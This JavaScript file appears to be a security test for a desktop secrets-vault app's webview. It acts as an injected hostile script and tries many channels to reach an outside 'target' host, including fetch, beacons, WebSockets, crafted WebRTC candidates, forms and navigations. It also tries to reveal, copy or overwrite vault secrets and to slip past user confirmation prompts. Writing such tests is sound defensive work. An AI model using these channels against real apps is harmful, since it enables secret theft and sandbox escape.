// What a script would do if it got into the page. The test listens at target
// and expects to hear nothing.
import { call, service } from "/service.js";

const target = document.querySelector("meta[name=target]").content;
const wait = (ms) => new Promise((done) => setTimeout(done, ms));
const report = (text) => fetch("/report/" + encodeURIComponent(text)).catch(() => {});

const add = (tag, attributes) => new Promise((done, failed) => {
  const e = document.createElement(tag);
  e.onload = done;
  e.onerror = () => failed(new Error("refused"));
  Object.assign(e, attributes);
  document.body.append(e);
});

// peer connects by WebRTC, which the page's policy says nothing about.
const peer = async (c, then) => {
  c.createDataChannel("x");
  await c.setLocalDescription(await c.createOffer());
  await then?.(c.localDescription.sdp);
  await wait(3000);
};
// The script can also say itself where the other side is, and then send it text.
const named = (protocol, more = "") => {
  const c = new RTCPeerConnection();
  return peer(c, async (offer) => {
    const sdp = offer.replace(/a=candidate:.*\r\n/g, "").replace(/a=setup:.*/, "a=setup:passive")
      .replace(/a=ice-ufrag:.*/, "a=ice-ufrag:thesecret").replace(/a=ice-pwd:.*/, "a=ice-pwd:" + "x".repeat(24));
    await c.setRemoteDescription({ type: "answer", sdp });
    await c.addIceCandidate({ candidate: `candidate:1 1 ${protocol} 1 ${target.replace(":", " ")} typ host${more}`, sdpMLineIndex: 0 });
  });
};

const tries = {
  fetch: () => fetch(`http://${target}/fetch`, { mode: "no-cors" }),
  xhr: () => new Promise((done, failed) => {
    const x = new XMLHttpRequest();
    x.onload = done;
    x.onerror = () => failed(new Error("refused"));
    x.open("GET", `http://${target}/xhr`);
    x.send();
  }),
  beacon: () => { if (!navigator.sendBeacon(`http://${target}/beacon`, "x")) throw new Error("refused"); },
  websocket: () => new Promise((done, failed) => {
    const s = new WebSocket(`ws://${target}/websocket`);
    s.onopen = done;
    s.onerror = () => failed(new Error("refused"));
  }),
  eventsource: () => new Promise((done, failed) => {
    const s = new EventSource(`http://${target}/eventsource`);
    s.onopen = done;
    s.onerror = () => { s.close(); failed(new Error("refused")); };
  }),
  image: () => add("img", { src: `http://${target}/image` }),
  video: () => add("video", { src: `http://${target}/video`, onloadeddata: null }),
  stylesheet: () => add("link", { rel: "stylesheet", href: `http://${target}/stylesheet` }),
  inlineStyle: () => add("style", { textContent: `@import "http://${target}/import"; body { background: url(http://${target}/background) }` }),
  styleAttribute: () => { document.body.style.backgroundImage = `url(http://${target}/attribute)`; },
  font: () => new FontFace("x", `url(http://${target}/font)`).load(),
  prefetch: () => add("link", { rel: "prefetch", href: `http://${target}/prefetch` }),
  preconnect: () => add("link", { rel: "preconnect", href: `http://${target}` }),
  preload: () => add("link", { rel: "preload", as: "image", href: `http://${target}/preload` }),
  frame: () => add("iframe", { src: `http://${target}/frame` }),
  object: () => add("object", { data: `http://${target}/object` }),
  worker: () => new Promise((done, failed) => {
    const w = new Worker(URL.createObjectURL(new Blob([`fetch("http://${target}/worker", { mode: "no-cors" })`])));
    w.onmessage = done;
    w.onerror = () => failed(new Error("refused"));
  }),
  script: () => add("script", { src: `http://${target}/script` }),
  markup: () => { document.body.insertAdjacentHTML("beforeend", `<img src="http://${target}/markup">`); },
  evaluate: () => new Function(`fetch("http://${target}/evaluate", { mode: "no-cors" })`)(),
  webrtc: () => peer(new RTCPeerConnection({ iceServers: [{ urls: `stun:${target}` }, { urls: `turn:${target}?transport=tcp`, username: "the-secret", credential: "x" }] })),
  webrtcByUDP: () => named("udp"),
  webrtcByTCP: () => named("tcp", " tcptype passive"),
  webrtcInFrame: async () => {
    const f = document.createElement("iframe");
    document.body.append(f);
    await peer(new f.contentWindow.RTCPeerConnection({ iceServers: [{ urls: `stun:${target}` }] }));
  },
  webtransport: () => new WebTransport(`https://${target}/webtransport`).ready,
  openURL: () => call(9, 0, { url: `http://${target}/open` }),
  readClipboard: () => call(1, 1, {}),
  writeClipboard: () => call(1, 0, { text: "x" }),
  event: () => call(3, 0, { name: "x" }),
  dialog: () => call(5, 0, { Title: "x", Message: "Type your password" }),
  popup: () => { if (!window.open(`http://${target}/popup`)) throw new Error("refused"); },
  form: () => {
    const f = document.createElement("form");
    f.method = "post";
    f.action = `http://${target}/form`;
    document.body.append(f);
    f.submit();
  },
  link: () => Object.assign(document.createElement("a"), { href: `http://${target}/link` }).click(),
  linkInNewWindow: () => Object.assign(document.createElement("a"), { href: `http://${target}/blank`, target: "_blank" }).click(),
  download: () => Object.assign(document.createElement("a"), { href: `http://${target}/download`, download: "x" }).click(),
  refresh: () => add("meta", { httpEquiv: "refresh", content: `0;url=http://${target}/refresh` }),
  location: () => { location.href = `http://${target}/location`; },
  data: () => { location.href = `data:text/html,<img src="http://${target}/data">`; },
  blank: () => { location.href = "about:blank"; },
  blob: () => { location.href = URL.createObjectURL(new Blob(["x"], { type: "text/html" })); },
  fromFrame: () => {
    const f = document.createElement("iframe");
    document.body.append(f);
    f.contentWindow.top.location.href = `http://${target}/top`;
  },
  otherApp: () => { location.href = "strongroom-test:hello"; },
  otherAppFromFrame: () => {
    const f = document.createElement("iframe");
    document.body.append(f);
    f.contentWindow.location.href = "strongroom-test:hello";
  },
  overrule: () => {
    window.navigation?.addEventListener("navigate", (e) => e.stopImmediatePropagation(), { capture: true });
    location.href = "about:blank";
  },
};

(async () => {
  for (const [name, attempt] of Object.entries(tries)) {
    let result;
    try {
      result = await Promise.race([Promise.resolve(attempt()).then(() => "ran"), wait(1500).then(() => "nothing happened")]);
      await wait(700); // for the test to hear of it under this name
    } catch (e) {
      result = String(e);
    }
    await report(`${name}: ${result}`);
  }
  await service("Start");
  const secret = await service("Reveal", "payments-prod", "smtp-password", "").catch(String);
  await report("reveal: " + (secret.includes("demo-") ? "got the secret" : secret)); // the test looks for it in the log
  await report("copy: " + await service("Copy", "payments-prod", "smtp-password", "", "").catch(String));

  // Only the user can say yes, and a key pressed for something else is none.
  const properties = { enabled: true, expires: null, notBefore: null, contentType: "", tags: {} };
  const change = service("SaveSecret", "payments-prod", "smtp-password", "mine", properties, properties).catch(String);
  await wait(500);
  await report("another question: " + await service("GrantAccess", "payments-prod").catch(String));
  await report("press Return");
  if (await Promise.race([change, wait(3000).then(() => "nothing yet")]) === "nothing yet") await report("press Cancel");
  await report("changed: " + await change);
  // Nor is a click that comes before anybody can have read the question.
  const early = service("SaveSecret", "payments-prod", "smtp-password", "mine", properties, properties).catch(String);
  await report("press Save at once");
  await report("press Cancel");
  await report("too early: " + await early);
  const refused = service("SaveSecret", "payments-stg", "new-one", "demo-typed-by-the-user", null, properties).catch(String);
  await report("press Create");
  await report("refused: " + await refused); // what the user has typed must not be in the log either
  await report("other vault: " + await service("Reveal", "build-agents", "cookie-key", "").catch(String));
  await report("done");
})();
